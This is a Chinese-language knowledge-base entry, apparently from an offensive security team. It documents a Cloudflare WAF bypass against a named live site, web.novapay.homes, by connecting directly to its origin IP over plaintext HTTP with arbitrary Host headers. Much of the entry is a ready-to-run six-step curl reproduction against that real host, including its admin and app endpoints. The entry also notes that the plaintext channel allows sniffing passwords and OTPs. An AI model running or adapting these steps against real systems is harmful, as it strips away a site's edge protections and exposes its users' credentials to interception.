# Nova 源站 13.207.150.66:80 —— nginx catch-all、无 Host 白名单、明文 HTTP ⇒ 整体绕过 Cloudflare

> 同族打法：kb#28247（24xbtc，CF 边缘 WAF 整体绕过 + UA/JNDI/CF-Connecting-IP 差分）、kb#27811（CF 源站 IP 暴露通用模板，含 Origin CA 确权口径）、kb#28933（ceopay.site 源站直连绕过）。
> **本条不需 Origin CA 证书**：源站直接是**明文 :80 + 任意 Host**，比 443 证书确权更容易，但判据要换成「任意 Host 均命中同一后端」。

## 原理
Cloudflare 前置站的防护（WAF 规则、速率限制、人机校验、Bot 管理）**只在边缘生效**。
若源站 nginx：

1. **没有回源白名单**（不限制只接受 CF 回源段），且
2. 是 **catch-all vhost**（`default_server` 或未定义 server_name 匹配），

则任何人用任意 Host 头直连源站 IP 都能拿到**完整的真实业务后端**。若该端口还是**明文 80**（不强制跳 443），
还额外获得一条不受 CF 加解密/改写影响、可明文嗅探口令与 OTP 的旁路。

## 前置条件
- 已定位源站 IP（证书反查 FOFA `cert="<域名>"`、crt.sh、DNS 历史、邮件头、SPA 里的内网地址）。
- 源站 :80 从公网可达（本实例已实测）。
- 零凭据。**无需**修改本地 DNS，也**无需**任何域名解析到该 IP。

## 复现（六步，缺一不可）
```bash
IP='13.207.150.66'; H='web.novapay.homes'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 对照：正常入口确实经 CF（拿到 server: cloudflare + cf-ray 才算对照组成立）
curl -sS -k -D- -o /dev/null "https://$H/m.html" -A "$UA" | grep -iE '^(HTTP|server|cf-ray|cf-cache-status)'
#   期望：HTTP/2 200 / server: cloudflare / cf-ray: ...-FRA / cf-cache-status: DYNAMIC

# ② 源站直连同一路径：字节级同源副本 + 真实 nginx 版本
curl -sS -D- "http://$IP/m.html" -H "Host: $H" -A "$UA" -o m_src.html | grep -iE '^(HTTP|server)'
printf 'src:  %s %s\n' "$(wc -c < m_src.html)" "$(md5sum m_src.html | cut -d' ' -f1)"
#   期望：HTTP/1.1 200 / server: nginx/1.24.0 (Ubuntu) / 653884B / md5 daf11ee0
#         （与 ① 的 CF 侧同路径字节一致 ⇒ 同一后端，非另一套站点）

# ③ 无 Host 白名单：换成完全无关的 Host 也命中同一后端
for h in "$H" novapay.homes www.novapay.homes www.novaindia.fit; do
  printf '%-22s ' "$h"
  curl -sS -o b.txt -w '%{http_code} %{size_download}\n' "http://$IP/public/brand" -H "Host: $h" -A "$UA"
done
#   期望：四行全 200 / 213B，正文 {"code":200,"message":"success","data":{"name":"Nova",...}}

# ④ 业务鉴权过滤器在直连路径上真实执行（不是 nginx 兜底页）
curl -sS "http://$IP/app/user/me" -H "Host: $H" -A "$UA"
#   期望：200 / 63B {"code":401,"message":"Unauthorized","timestamp":...}
#   判读：业务 401（而非 nginx 404/502）⇒ 全部 /app/** 接口均可直连触达

# ⑤ 后台面同样在直连路径上
curl -sS -o ad.txt -w '%{http_code} %{size_download}\n' "http://$IP/admin/auth/login" -H "Host: $H" -A "$UA"
cat ad.txt   # 期望 200 / 82B {"code":5000,"message":"系统内部错误",...}，非 502 ⇒ 后端存活

# ⑥ 明文通道确认：全程 http:// 直连成功、无 301/308 跳 443
#   若出现 301/308 → 该实例强制 HTTPS，需换 :443 走证书确权路线（kb#27811）
```

## 判据表
| 现象 | 结论 |
|---|---|
| CF 入口 `server: cloudflare` + `cf-ray` | 对照组成立（确认目标确实有 CF 前置） |
| 源站 http 直连同路径字节一致 + `server: nginx/1.24.0` | 命中真实源站，非另一套站点 |
| **多个不同 Host（含完全无关域名）全部命中同一业务后端** | catch-all + 无 Host 白名单 ⇒ 旁路成立 |
| `/app/**` 返回业务 401 / `/admin/**` 返回业务 5000（非 502/404） | 后端在场，全部接口可直连打 |
| :80 直接 200，无 301/308 | 明文通道，额外获得口令/OTP 嗅探面 |
| 源站 IP 返回 403/502/404 或连接拒绝 | 已配回源白名单/ACL，本条不成立 |
| 只有指定 Host 命中，其余 404 | 有 server_name 白名单，只能算「源站 IP 暴露」，不能算「WAF 绕过」 |

## 失败常见原因
1. **走代理**直连源站 → 502/000/TLS EOF；全部 `--noproxy '*'`。
2. 拿不到 CF 对照组就直接判绕过 → 必须同时打 CF 入口与源站，行为差分才成立。
3. 只用绑定域名一个 Host 就下结论 → 无法区分「server_name 白名单」与「catch-all」。
4. 看到 502 就以为源站挂了 → 可能是 nginx 无匹配 vhost；换绑定 Host 或改 :443 再看。
5. 把「源站 IP 暴露」当最终结论 → 必须继续验证「后端可达 + 全 Host 命中 + 接口层真实执行」。

## 影响与边界（诚实）
- **已证**：CF 侧 WAF 规则、发码频控（2004）、后台登录 403 锁定等**边缘层**管控在直连路径上不再生效；
  明文 80 通道可用于提交口令/OTP 时的中间人观测。
- **未证**：后端自身限速/锁定仍存在（本任务另一条 finding 已实测 `/app/auth/login` 无频控、`/admin/auth/login` 6 次锁定）。
  本轮**未**在直连路径上新增认证绕过或数据泄露，故不叠加认证类结论。
- 直连不是「拿到权限」，只是**绕过一层防护**；后续仍需按应用层漏洞推进，且必须自己控制请求速率。